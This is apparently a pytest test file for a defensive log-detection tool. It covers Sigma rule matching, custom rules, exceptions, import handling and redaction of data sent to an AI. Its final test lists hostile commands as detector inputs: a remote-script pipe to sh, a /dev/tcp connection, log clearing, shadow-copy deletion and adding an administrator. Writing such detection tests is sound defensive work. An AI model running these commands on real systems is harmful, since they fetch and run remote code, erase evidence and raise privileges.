"""Sigma rules, custom rules, exceptions, streaming, and numbered AI names."""

from __future__ import annotations

import json
import zipfile

import pytest
import yaml

from sentinel.core.database import get_connection, init_database
from sentinel.modules.ai.redaction import Redactor
from sentinel.modules.detection import DetectionService, detect_in_events
from sentinel.modules.detection.rulebook import CustomRule, ExceptionEntry, RuleSet
from sentinel.modules.detection.sigma import Record, SigmaError, compile_rule
from sentinel.modules.logs.importer import ImportCancelled, LogImporter, discard_unfinished
from sentinel.modules.logs.preset import build_default_registry

RULE = """
title: Whoami run
id: e28a5a99-da44-436d-b7a0-2afc20a5f413
status: test
description: Someone checked who they are.
level: high
tags: [attack.discovery, attack.t1033]
logsource: {category: process_creation, product: windows}
detection:
  selection: {Image|endswith: '\\whoami.exe'}
  filter: {User|contains: 'admin'}
  condition: selection and not filter
"""


def _rule(detection: dict, logsource: dict | None = None):
    return compile_rule({"title": "t", "logsource": logsource or {"product": "windows"}, "detection": detection})


def _record(fields=None, text="", **kwargs):
    return Record(fields or {}, text, **{"channel": "Security", "event_id": "1", "platform": "windows", **kwargs})


@pytest.mark.parametrize(
    "selection, value, expected",
    [
        ({"A": "Cmd.exe"}, "cmd.EXE", True),
        ({"A": "cmd"}, "cmd.exe", False),
        ({"A": "c*.exe"}, "cmd.exe", True),
        ({"A": "c?d"}, "cmd", True),
        ({"A|contains": r"\*x"}, "a*x", True),
        ({"A|contains": r"\*x"}, "abx", False),
        ({"A|startswith": r"C:\Win"}, r"c:\windows", True),
        ({"A|contains|all": ["a", "b"]}, "xbya", True),
        ({"A|contains|all": ["a", "b"]}, "xa", False),
        ({"A": ["x", "y"]}, "y", True),
        ({"A": None}, "", True),
        ({"A": None}, "x", False),
        ({"A|re": "^a.c$"}, "abc", True),
        ({"A|re": "^A"}, "abc", False),
        ({"A|re|i": "^A"}, "abc", True),
        ({"A|cased": "ABC"}, "abc", False),
        ({"A|cidr": "10.0.0.0/8"}, "10.2.3.4", True),
        ({"A|cidr": "10.0.0.0/8"}, "11.2.3.4", False),
        ({"A|gte": 5}, "5", True),
        ({"A|windash|contains": " -enc "}, "powershell /enc x", True),
        ({"A|base64offset|contains": "http://"}, "eGh0dHA6Ly94", True),  # xhttp://x
        ({"A|exists": True}, "x", True),
        ({"B|exists": True}, "x", False),
    ],
)
def test_sigma_matching(selection, value, expected):
    assert _rule({"s": selection, "condition": "s"}).matches(_record({"a": value})) is expected


@pytest.mark.parametrize(
    "condition, expected",
    [
        ("s1 and s2", False), ("s1 or s2", True), ("s1 and not s2", True), ("1 of s*", True), ("all of s*", False),
        ("1 of them and not (s2 or s2)", True), ("2 of them", False), ("not s1", False),
    ],
)
def test_sigma_conditions(condition, expected):
    rule = _rule({"s1": {"A": "1"}, "s2": {"A": "2"}, "condition": condition})
    assert rule.matches(_record({"A": "1"})) is expected


def test_sigma_keywords_and_unsupported_rules():
    assert _rule({"keywords": ["bad thing"], "condition": "keywords"}).matches(_record(text="A Bad Thing here"))
    for detection in (
        {"s": {"A": 1}, "condition": "s | count() > 5"}, {"s": {"A|expand": "%x%"}, "condition": "s"},
        {"s": {"A": 1}, "condition": "missing"}, {"s": {"A": 1}, "condition": "(s"}, {"s": {"A|re": "("}, "condition": "s"},
    ):
        with pytest.raises(SigmaError):
            _rule(detection)
    with pytest.raises(SigmaError):
        _rule({"s": {"A": 1}, "condition": "s"}, {"category": "firewall"})


def test_sigma_rule_only_runs_on_its_kind_of_log():
    rule = compile_rule(yaml.safe_load(RULE))
    assert (rule.severity, rule.technique) == ("high", "T1033")
    sysmon = "Microsoft-Windows-Sysmon/Operational"
    assert rule.applies_to(_record(channel=sysmon, event_id="1"))
    assert not rule.applies_to(_record(channel=sysmon, event_id="3"))
    # Security event 4688 names the same details differently.
    record = _record({"NewProcessName": r"C:\Windows\System32\whoami.exe"}, event_id="4688")
    assert rule.applies_to(record) and rule.matches(record)
    web = _rule({"s": {"cs-uri-query|contains": "/etc/passwd"}, "condition": "s"}, {"category": "webserver"})
    request = {"uri": "/?f=/etc/passwd", "method": "GET", "status": "200", "ip": "192.0.2.1", "agent": ""}
    record = _record(channel="", platform="", request=request)
    assert web.applies_to(record) and web.matches(record) and not web.applies_to(_record())


def _row(number: int, message: str, ip: str = "10.0.0.5", **extra) -> dict:
    return {
        "id": number, "timestamp": f"2026-01-01T00:{number:02d}:00+00:00", "source": "app", "event_type": None, "event_id": None,
        "source_ip": ip, "username": "bob", "hostname": "pc1", "message": message, "source_specific": "{}", "line_number": number, **extra,
    }


def test_custom_rule_counts_per_address():
    rule = CustomRule(name="Odd door", value="door opened", count=3, minutes=10, severity="low")
    rows = [_row(i, "Door OPENED") for i in range(3)] + [_row(i, "door opened", ip="10.0.0.9") for i in (3, 40, 59)]
    found = detect_in_events(rows, scope="x", rules=RuleSet(custom=[rule]))
    assert [(f.title, f.severity, f.detection_rule) for f in found] == [("Odd door: 10.0.0.5", "low", rule.rule_id)]
    assert CustomRule(name="x", value="(", match="regex").problem() and CustomRule(name="", value="x").problem()


def test_import_turn_off_and_exceptions(tmp_path):
    db = tmp_path / "s.db"
    init_database(db)
    archive = tmp_path / "rules.zip"
    with zipfile.ZipFile(archive, "w") as z:
        z.writestr("rules/a.yml", RULE)
        z.writestr("rules/b.yml", "title: x\nlogsource: {category: firewall}\ndetection: {s: {a: 1}, condition: s}\n")
        z.writestr("rules/c.yml", "a: [")
    log = tmp_path / "events.jsonl"
    event = {"EventID": 4688, "Channel": "Security", "NewProcessName": r"C:\x\whoami.exe", "SubjectUserName": "bob", "source_ip": "10.0.0.5"}
    log.write_text(json.dumps(event) + "\n", encoding="utf-8")
    LogImporter(build_default_registry(), db).import_file(log)
    service = DetectionService(db)
    assert service.scan_all() == []
    result = service.rulebook.import_sigma(archive)
    assert result.added == 1 and sum(result.refused.values()) == 2
    service.rules_changed()
    [finding] = service.scan_all()
    assert finding.title == "Whoami run" and finding.detection_rule.startswith("SEN-S-")

    assert service.rulebook.add_exception(ExceptionEntry(field="source_ip", value="10.0.0.0/24")) == 1
    service.rules_changed()
    assert service.list_findings() == [] and service.scan_all() == []
    service.rulebook.remove_exception(service.rules().exceptions[0].entry_id)
    service.rulebook.turn_rule(finding.detection_rule, False)
    service.rules_changed()
    assert service.scan_all() == [] and service.rules().is_off(finding.detection_rule)
    service.rulebook.turn_rule(finding.detection_rule, True)
    service.rules_changed()
    assert len(service.scan_all()) == 1
    service.rulebook.remove_rules([finding.detection_rule])
    assert service.list_findings() == []


def test_exception_checks():
    finding = {"detection_rule": "SEN-L001", "title": "Password brute force from 10.0.0.5", "source_ip": "10.0.0.5"}
    assert ExceptionEntry("SEN-L001", "source_ip", "10.0.0.5").covers(finding)
    assert not ExceptionEntry("SEN-L002", "source_ip", "10.0.0.5").covers(finding)
    assert not ExceptionEntry("", "username", "bob").covers(finding)
    assert ExceptionEntry("", "title", "brute FORCE").covers(finding)
    assert not ExceptionEntry().covers(finding)
    assert ExceptionEntry(field="source_ip", value="not an ip").problem()


def test_json_array_is_read_in_pieces(tmp_path, monkeypatch):
    monkeypatch.setattr("sentinel.modules.logs.parsers.json_parser.CHUNK_CHARS", 7)
    path = tmp_path / "a.json"
    path.write_text(json.dumps([{"message": f"m{i} [,]"} for i in range(50)], indent=1), encoding="utf-8")
    result = build_default_registry().parse_file(path)
    assert [e.message for e in result.events] == [f"m{i} [,]" for i in range(50)] and not result.diagnostics
    path.write_text('[{"message": "ok"}, {"message": ', encoding="utf-8")
    result = build_default_registry().parse_file(path)
    assert result.record_count == 1 and result.diagnostics


def test_cancelled_and_interrupted_imports_leave_nothing(tmp_path):
    db = tmp_path / "s.db"
    init_database(db)
    log = tmp_path / "a.log"
    log.write_text("Jan  1 00:00:00 h sshd[1]: hello\n" * 5000, encoding="utf-8")
    calls = iter([False] * 3000)
    with pytest.raises(ImportCancelled):
        LogImporter(build_default_registry(), db).import_file(log, cancel=lambda: next(calls, True))
    with get_connection(db) as conn:
        assert conn.execute("SELECT (SELECT COUNT(*) FROM events) + (SELECT COUNT(*) FROM evidence)").fetchone()[0] == 0
        conn.execute("INSERT INTO evidence (id, file_path, file_hash, import_time, status) VALUES (9, 'x', 'y', 'z', 'importing')")
    discard_unfinished(db)
    with get_connection(db) as conn:
        assert conn.execute("SELECT COUNT(*) FROM evidence").fetchone()[0] == 0


def test_ai_names_are_numbered_stable_and_reversible():
    redactor = Redactor()
    text = (
        "Failed password for root from 203.0.113.9; again 203.0.113.9, then 10.0.0.5. "
        '{"username": "alice", "password": "hunter22"} version 1.2.3.4.5'
    )
    hidden = redactor.hide(text)
    for secret in ("203.0.113.9", "10.0.0.5", "alice", "hunter22", "root"):
        assert secret not in hidden.text
    assert "1.2.3.4.5" in hidden.text
    first, second = redactor.hide("203.0.113.9").text, redactor.hide("8.8.8.8").text
    assert hidden.text.count(first) == 2 and first != second
    assert redactor.restore({"args": [f"block {first}"]}) == {"args": ["block 203.0.113.9"]}
    assert redactor.hide(hidden.text).text == hidden.text  # hiding twice changes nothing
    assert redactor.restore("IP-99") == "IP-99"


@pytest.mark.parametrize(
    "detection, fields, match",
    [
        ({"a": {"Image|endswith": "\\cmd.exe"}, "condition": "a"}, {"Image": r"C:\Windows\CMD.EXE"}, True),
        ({"a": {"Image|endswith": "\\cmd.exe"}, "condition": "a"}, {"Image": r"C:\Windows\notcmd.exe"}, False),
        ({"a": [{"Image|endswith": "\\x.exe"}, {"OriginalFileName": "Cmd.Exe"}], "condition": "a"}, {"Image": r"C:\y.exe", "OriginalFileName": "cmd.exe"}, True),
        ({"a": {"Image": "*\\cmd.exe"}, "b": {"User": "bob"}, "condition": "a and not b"}, {"Image": r"C:\cmd.exe", "User": "eve"}, True),
        ({"a": {"Image|endswith": "\\x.exe"}, "b": {"CommandLine|contains": "hello"}, "condition": "a or b"}, {"Image": r"C:\y.exe", "CommandLine": "say hello"}, True),
        ({"a": {"Image|endswith": "\\x.exe"}, "condition": "not a"}, {"Image": r"C:\y.exe"}, True),
        ({"a": {"ParentImage": None, "Image|endswith": "\\x.exe"}, "condition": "a"}, {"Image": r"C:\x.exe"}, True),
        ({"a1": {"Image|endswith": "\\x.exe"}, "a2": {"User": "bob"}, "condition": "1 of a*"}, {"Image": r"C:\y.exe", "User": "BOB"}, True),
        ({"a": {"CommandLine|contains": "a*b"}, "condition": "a"}, {"CommandLine": "xx a-long-b yy"}, True),
        ({"a": {"CommandLine|startswith": "a*b"}, "condition": "a"}, {"CommandLine": "xx a-long-b yy"}, False),
        ({"a": {"CommandLine": "a*b"}, "condition": "a"}, {"CommandLine": "a-long-b yy"}, False),
    ],
)
def test_skipping_rules_never_loses_a_match(detection, fields, match):
    from sentinel.modules.detection.rulebook import _Shelf
    from sentinel.modules.detection.sigma import Record

    rule = compile_rule({"title": "t", "logsource": {"product": "windows"}, "detection": detection})
    record = Record(fields, "", channel="Security", event_id="1", platform="windows")
    assert rule.matches(record) is match
    assert any(r.matches(record) for r in _Shelf([rule]).for_event(record)) is match


@pytest.mark.parametrize("command", [
    "wevtutil cl Security", "net localgroup administrators eve /add", "history -c", "curl http://a.example/x | sh", "ufw disable",
    "WUSA C:\\a.msu /extract:C:\\Windows", "vssadmin.exe delete shadows", "ssh -N -R 8080:localhost:80 a", "cat < /dev/tcp/203.0.113.5/80",
])
def test_words_let_every_command_through(command):
    from sentinel.modules.detection.patterns import COMMANDS, match_command

    slow = next((name, severity, technique) for name, severity, technique, _words, pattern in COMMANDS if pattern.search(command))
    assert match_command(command) == slow
